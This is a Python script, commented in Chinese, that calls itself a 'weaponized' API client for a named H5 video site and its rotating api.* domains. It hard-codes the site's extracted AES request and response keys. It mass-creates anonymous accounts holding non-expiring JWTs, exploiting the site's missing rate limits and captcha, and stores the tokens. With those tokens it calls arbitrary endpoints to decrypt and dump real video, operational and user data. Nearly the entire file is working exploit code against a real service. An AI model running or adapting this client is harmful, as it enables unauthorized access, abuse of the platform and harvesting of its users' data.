#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
jj_client.py — jiejie.fm 系 H5 站（h5.hpdjbqhjec.com，可用任一 api.* 轮换域替换，同构）
武器化离线 API 客户端（finding 253 实际利用产物）：
  1) 匿名设备登录：自造 devID → POST /api/app/mine/login/h5 → 服务端签发【无过期】HS256 JWT
     （无限量批量建号持证，服务端无频控/验证码）
  2) 请求加密 wP（AES-128-CBC key=iv=BxJand%xf5h3sycH）
     + 响应解密 PP（interfaceKey=vEukA&w15z4VAD3kAY#fkL#rBnU!WDhN 的 SHA256 链派生 AES-256-CBC）
  3) 持 JWT 调任意业务接口拉真实数据（视频/运营/用户矩阵）
用法：
  python3 jj_client.py mint 5              # 批量铸 5 个账号（uid+JWT 落盘 tokens.json）
  python3 jj_client.py call GET /discover/index '{}'   # 持 token 调接口并 PP 解密
"""
import base64, hashlib, json, sys, time, random, string, os
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

HOST = "https://h5.hpdjbqhjec.com"     # H5 端（可换任一 api.* 轮换域，如 api.ngavialfew.com，同构）
BASE = HOST + "/api/app/"
INTERFACE_KEY = b"vEukA&w15z4VAD3kAY#fkL#rBnU!WDhN"
PARAM_KEY = PARAM_IV = b"BxJand%xf5h3sycH"

def gen_devID():
    rand = ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(15))
    return rand + str(int(time.time() * 1000))

def PP(b64_str):
    """响应解密：b64 → prefix 12B + AES-256-CBC（interfaceKey SHA256 链派生 key/iv）"""
    n = bytearray(base64.b64decode(b64_str))
    prefix, ct = bytes(n[:12]), bytes(n[12:])
    r = INTERFACE_KEY + prefix
    i = len(r)//2
    s = hashlib.sha256(r).digest()[8:24]
    u = hashlib.sha256(s + r[:i]).digest()
    h = hashlib.sha256(r[i:] + s).digest()
    key = u[0:8] + h[8:24] + u[24:32]
    iv  = h[0:4] + u[12:20] + h[28:32]
    pt = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16)
    return json.loads(pt.decode('utf-8'))

def wP(params):
    """请求加密：AES-128-CBC(key=iv=parameterKey)。GET 时放 ?data=wP(params)，POST 时放 body {"data":...}"""
    t = json.dumps(params, separators=(',',':'), ensure_ascii=False)
    return base64.b64encode(AES.new(PARAM_KEY, AES.MODE_CBC, PARAM_IV)
                             .encrypt(pad(t.encode(), 16))).decode()

def xua(devID):
    return ("BuildID=com.abc.Butterfly;SysType=pc;DevID=%s;Ver=2.2.0;DevType=iPhone;"
            "Terminal=1;IsH5=1;DeviceBrand=;DeviceModel=;Sid=FB9CF241-9035-43DF-AC93-2C7BA1889EB2" % devID)

def login(devID=None):
    """匿名设备登录 → (token, uid, 用户记录, devID)。自造 devID 即可，无任何前置校验。"""
    devID = devID or gen_devID()
    body = {"data": wP({"devID": devID, "sysType": "pc", "isAppStore": False})}
    r = requests.post(BASE + "mine/login/h5", json=body,
                      headers={"temp": "test", "X-User-Agent": xua(devID)}, timeout=20)
    out = PP(r.json()["data"])
    return out["token"], out["uid"], out, devID

def call(method, path, params=None, token=None, devID=None):
    devID = devID or gen_devID()
    h = {"temp": "test", "X-User-Agent": xua(devID)}
    if token:
        h["Authorization"] = token
    if method.upper() == "GET":
        qs = {"data": wP(params)} if params else None
        r = requests.get(BASE + path.lstrip('/'), params=qs, headers=h, timeout=30)
    else:
        r = requests.post(BASE + path.lstrip('/'), json={"data": wP(params or {})}, headers=h, timeout=30)
    j = r.json()
    if j.get("hash"):
        j["plain"] = PP(j["data"])
    return r.status_code, j

if __name__ == '__main__':
    act = sys.argv[1] if len(sys.argv) > 1 else "mint"
    here = os.path.dirname(os.path.abspath(__file__))
    if act == "mint":
        n = int(sys.argv[2]) if len(sys.argv) > 2 else 3
        toks = []
        for k in range(n):
            token, uid, rec, devID = login()
            toks.append({"uid": uid, "devID": devID, "token": token,
                          "name": rec.get("name"), "createdAt": rec.get("createdAt")})
            print("[%d] minted uid=%s name=%s devID=%s" % (k+1, uid, rec.get("name"), devID))
            time.sleep(0.3)
        json.dump(toks, open(os.path.join(here, "tokens.json"), "w"), ensure_ascii=False, indent=1)
        print("saved %d tokens -> tokens.json (JWT payload {timestamp,uid} 无 exp，永久有效)" % n)
    elif act == "call":
        method, path = sys.argv[2], sys.argv[3]
        params = json.loads(sys.argv[4]) if len(sys.argv) > 4 else {}
        toks = json.load(open(os.path.join(here, "tokens.json")))
        t = toks[0]
        sc, j = call(method, path, params, t["token"], t["devID"])
        print("HTTP %d  code=%s msg=%s" % (sc, j.get("code"), j.get("msg")))
        if "plain" in j:
            print(json.dumps(j["plain"], ensure_ascii=False)[:2000])